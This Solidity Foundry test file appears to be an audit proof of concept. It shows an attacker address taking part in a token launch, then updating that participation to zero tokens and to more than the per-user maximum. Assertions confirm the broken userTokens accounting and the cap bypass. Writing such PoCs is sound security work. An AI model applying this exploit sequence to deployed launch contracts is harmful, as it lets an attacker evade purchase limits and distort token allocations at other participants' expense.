// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Types.sol";

contract Exploit_259_L04_r1 is ExhibitHarness {
    address internal attacker = address(0xA11CE);
    bytes32 internal constant NEW_ID = keccak256("new-zero-id");
    bytes32 internal constant NEW_ID2 = keccak256("new-overmax-id");

    function _setLowPrice() private {
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            testLaunchGroupId,
            address(currency),
            CurrencyConfig({tokenPriceBps: 1e6, isEnabled: true})
        );
    }

    function _fundAttacker() private {
        vm.prank(admin.addr);
        currency.transfer(attacker, 5000 * 10 ** launch.tokenDecimals());
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _updateToZero() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: testLaunchParticipationId,
            newLaunchParticipationId: NEW_ID,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: 0,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }

    function _updateToOverMax() private {
        uint256 max = launch.getLaunchGroupSettings(testLaunchGroupId).maxTokenAmountPerUser;
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: NEW_ID,
            newLaunchParticipationId: NEW_ID2,
            userId: testUserId,
            userAddress: attacker,
            tokenAmount: max + 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _attacker(attacker);

        _setupLaunchGroup();
        _setLowPrice();
        _fundAttacker();
        _participate();

        uint256 beforeTokens = launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId);
        _updateToZero();

        uint256 afterTokens = launch.getUserTokensByLaunchGroup(testLaunchGroupId, testUserId);
        ParticipationInfo memory zeroInfo = launch.getParticipationInfo(NEW_ID);

        assertEq(zeroInfo.tokenAmount, 0, "zero-token participation not recorded");
        assertGt(afterTokens, 0, "zero update should leave userTokens > 0 due to currency/token mix");
        assertGt(beforeTokens, afterTokens, "userTokens should only decrease by refund currency amount");

        _updateToOverMax();
        ParticipationInfo memory overInfo = launch.getParticipationInfo(NEW_ID2);
        uint256 max = launch.getLaunchGroupSettings(testLaunchGroupId).maxTokenAmountPerUser;
        assertGt(overInfo.tokenAmount, max, "maxTokenAmountPerUser bypass failed");
    }
}
